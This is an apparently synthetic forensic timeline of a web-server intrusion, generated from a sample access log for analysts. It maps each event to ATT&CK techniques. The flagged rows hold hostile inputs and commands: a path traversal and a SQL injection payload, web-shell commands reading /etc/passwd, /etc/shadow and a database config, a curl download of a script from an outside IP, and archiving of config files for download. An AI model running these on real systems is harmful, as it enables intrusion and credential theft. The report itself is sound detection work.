# Web Access Timeline

- **Source:** `sample_web_access.log`
- **SHA-256:** `3fd9c514281dc9ecdd6e2218232142fbd67b6aec885b8ebb81188642924abca3`
- **Events parsed:** 65 (rejected lines: 0)
- **Events flagged:** 41
- **Severity:** CRITICAL 15, HIGH 5, MEDIUM 17, LOW 3, INFO 1
- **Times:** UTC

A flag is a lead for an analyst, not a conclusion.

| Time (UTC) | Line | Severity | Phase | Source IP | Request or command | Status | Bytes | Rules | ATT&CK | Notes |
|---|---|---|---|---|---|---|---|---|---|---|
| 2026-11-17 09:02:11 | 8 | MEDIUM | Reconnaissance | 203.0.113.45 | GET / | 200 | 5120 | R001 | T1595.002 | Scanner user agent |
| 2026-11-17 09:02:12 | 9 | MEDIUM | Reconnaissance | 203.0.113.45 | GET /robots.txt | 200 | 68 | R001 | T1595.002 | Scanner user agent |
| 2026-11-17 09:02:12 | 10 | MEDIUM | Reconnaissance | 203.0.113.45 | GET /.git/HEAD | 404 | 196 | R001, R002 | T1595.002, T1595.003 | Scanner user agent; Sensitive path probe |
| 2026-11-17 09:02:14 | 11 | INFO | Reconnaissance | 203.0.113.45 | \x16\x03\x01 | 400 | 226 | R010 | - | Non-HTTP or malformed request |
| 2026-11-17 09:03:30 | 12 | MEDIUM | Reconnaissance | 203.0.113.45 | GET /admin/ | 401 | 381 | R001, R002 | T1595.002, T1595.003 | Scanner user agent; Sensitive path probe |
| 2026-11-17 09:03:31 | 13 | MEDIUM | Reconnaissance | 203.0.113.45 | GET /.env | 403 | 199 | R001, R002 | T1595.002, T1595.003 | Scanner user agent; Sensitive path probe |
| 2026-11-17 09:03:32 | 14 | MEDIUM | Reconnaissance | 203.0.113.45 | GET /wp-login.php | 404 | 196 | R001, R002 | T1595.002, T1595.003 | Scanner user agent; Sensitive path probe |
| 2026-11-17 09:03:33 | 15 | MEDIUM | Reconnaissance | 203.0.113.45 | GET /phpmyadmin/ | 404 | 196 | R001, R002 | T1595.002, T1595.003 | Scanner user agent; Sensitive path probe |
| 2026-11-17 09:03:34 | 16 | MEDIUM | Reconnaissance | 203.0.113.45 | GET /backup.zip | 404 | 196 | R001, R002 | T1595.002, T1595.003 | Scanner user agent; Sensitive path probe |
| 2026-11-17 09:03:35 | 17 | MEDIUM | Reconnaissance | 203.0.113.45 | GET /config.php.bak | 404 | 196 | R001, R002 | T1595.002, T1595.003 | Scanner user agent; Sensitive path probe |
| 2026-11-17 09:03:36 | 18 | MEDIUM | Reconnaissance | 203.0.113.45 | GET /server-status | 403 | 199 | R001, R002 | T1595.002, T1595.003 | Scanner user agent; Sensitive path probe |
| 2026-11-17 09:03:37 | 19 | MEDIUM | Reconnaissance | 203.0.113.45 | GET /test.php | 404 | 196 | R001, R009 | T1595.002, T1595.003 | Scanner user agent; 8 client errors within 60 s |
| 2026-11-17 09:03:38 | 20 | MEDIUM | Reconnaissance | 203.0.113.45 | GET /old/ | 404 | 196 | R001 | T1595.002 | Scanner user agent |
| 2026-11-17 09:03:39 | 21 | MEDIUM | Reconnaissance | 203.0.113.45 | GET /portal/ | 302 | 0 | R001 | T1595.002 | Scanner user agent |
| 2026-11-17 09:03:40 | 22 | MEDIUM | Reconnaissance | 203.0.113.45 | GET /uploads/ | 200 | 948 | R001 | T1595.002 | Scanner user agent |
| 2026-11-17 09:05:47 | 24 | LOW | Upload | 192.0.2.24 | POST /portal/upload.php | 200 | 412 | R005 | - | File upload accepted (review) |
| 2026-11-17 09:08:15 | 28 | MEDIUM | Exploit attempt | 203.0.113.45 | GET /portal/item.php?page=../../../../etc/passwd | 400 | 226 | R003 | T1190 | Path traversal pattern |
| 2026-11-17 09:08:52 | 29 | MEDIUM | Exploit attempt | 203.0.113.45 | GET /portal/item.php?id=1' OR 1=1-- - | 500 | 612 | R004 | T1190 | SQL injection pattern |
| 2026-11-17 09:13:05 | 33 | LOW | Upload | 203.0.113.45 | POST /portal/upload.php | 415 | 143 | R005 | - | File upload rejected (review) |
| 2026-11-17 09:13:48 | 34 | LOW | Upload | 203.0.113.45 | POST /portal/upload.php | 415 | 143 | R005 | - | File upload rejected (review) |
| 2026-11-17 09:15:10 | 35 | MEDIUM | Web shell | 203.0.113.45 | GET /uploads/avatars/shell.php | 404 | 196 | R006 | T1505.003 | Script in upload directory requested (HTTP 404) |
| 2026-11-17 09:16:02 | 36 | HIGH | Upload | 203.0.113.45 | POST /portal/upload.php | 200 | 414 | R005, R011 | T1190, T1505.003 | File upload accepted (review); Same IP requested an uploaded script 18 s later |
| 2026-11-17 09:16:20 | 37 | HIGH | Web shell | 203.0.113.45 | GET /uploads/avatars/avatar&#95;7731.phtml | 200 | 0 | R006 | T1505.003 | Script in upload directory returned 2xx |
| 2026-11-17 09:17:01 | 38 | CRITICAL | Command execution | 203.0.113.45 | CMD: id | 200 | 54 | R006, R007 | T1505.003, T1059.004, T1033 | Script in upload directory returned 2xx; User discovery |
| 2026-11-17 09:17:14 | 39 | CRITICAL | Command execution | 203.0.113.45 | CMD: whoami | 200 | 9 | R006, R007 | T1505.003, T1059.004, T1033 | Script in upload directory returned 2xx; User discovery |
| 2026-11-17 09:17:40 | 40 | CRITICAL | Command execution | 203.0.113.45 | CMD: uname -a | 200 | 121 | R006, R007 | T1505.003, T1059.004, T1082 | Script in upload directory returned 2xx; System information discovery |
| 2026-11-17 09:18:22 | 41 | CRITICAL | Command execution | 203.0.113.45 | CMD: ls -la ../../portal | 200 | 733 | R006, R007 | T1505.003, T1059.004, T1083 | Script in upload directory returned 2xx; File discovery |
| 2026-11-17 09:19:05 | 42 | CRITICAL | Command execution | 203.0.113.45 | CMD: cat /etc/passwd | 200 | 1894 | R006, R007 | T1505.003, T1059.004, T1087.001 | Script in upload directory returned 2xx; Local account discovery |
| 2026-11-17 09:20:11 | 43 | CRITICAL | Command execution | 203.0.113.45 | CMD: ps aux | 200 | 9216 | R006, R007 | T1505.003, T1059.004, T1057 | Script in upload directory returned 2xx; Process discovery |
| 2026-11-17 09:20:49 | 44 | CRITICAL | Command execution | 203.0.113.45 | CMD: ss -tulpn | 200 | 688 | R006, R007 | T1505.003, T1059.004, T1049 | Script in upload directory returned 2xx; Network connection discovery |
| 2026-11-17 09:22:30 | 45 | CRITICAL | Command execution | 203.0.113.45 | CMD: cat /etc/shadow | 200 | 0 | R006, R007 | T1505.003, T1059.004, T1003.008 | Script in upload directory returned 2xx; Password hash access attempt |
| 2026-11-17 09:34:07 | 48 | CRITICAL | Command execution | 198.51.100.77 | CMD: id | 200 | 54 | R006, R007 | T1505.003, T1059.004, T1033 | Script in upload directory returned 2xx; User discovery |
| 2026-11-17 09:34:39 | 49 | CRITICAL | Command execution | 198.51.100.77 | CMD: cat ../../portal/config/db.php | 200 | 356 | R006, R007 | T1505.003, T1059.004, T1552.001 | Script in upload directory returned 2xx; Credential or config file access |
| 2026-11-17 09:36:15 | 50 | CRITICAL | Command execution | 198.51.100.77 | CMD: crontab -l | 200 | 0 | R006, R007 | T1505.003, T1059.004, T1053.003 | Script in upload directory returned 2xx; Cron inspection or change |
| 2026-11-17 09:38:02 | 51 | CRITICAL | Command execution | 198.51.100.77 | CMD: curl -s hxxp://198.51.100.77/u.sh -o /tmp/.cache-u | 200 | 0 | R006, R007 | T1505.003, T1059.004, T1105 | Script in upload directory returned 2xx; Remote file download |
| 2026-11-17 09:38:20 | 52 | CRITICAL | Command execution | 198.51.100.77 | CMD: ls -la /tmp/.cache-u | 200 | 63 | R006, R007 | T1505.003, T1059.004, T1083 | Script in upload directory returned 2xx; File discovery |
| 2026-11-17 09:41:33 | 54 | HIGH | Web shell | 198.51.100.77 | POST /uploads/avatars/avatar&#95;7731.phtml | 200 | 0 | R006 | T1505.003 | Script in upload directory returned 2xx; POST body is not logged: content unknown |
| 2026-11-17 09:42:05 | 55 | CRITICAL | Command execution | 198.51.100.77 | CMD: crontab -l | 200 | 27 | R006, R007 | T1505.003, T1059.004, T1053.003 | Script in upload directory returned 2xx; Cron inspection or change |
| 2026-11-17 09:47:18 | 58 | CRITICAL | Command execution | 198.51.100.77 | CMD: tar czf p.tgz ../../portal/config | 200 | 0 | R006, R007 | T1505.003, T1059.004, T1560.001 | Script in upload directory returned 2xx; Data archived |
| 2026-11-17 09:47:51 | 59 | HIGH | Collection / exfiltration | 198.51.100.77 | GET /uploads/avatars/p.tgz | 200 | 6144 | R008 | T1041 | Archive downloaded from upload directory (6144 bytes) |
| 2026-11-17 09:58:26 | 61 | HIGH | Command execution | 198.51.100.77 | CMD: sudo -l | 500 | 0 | R006, R007 | T1505.003, T1059.004, T1069.001 | Script in upload directory requested (HTTP 500); Local privilege discovery |
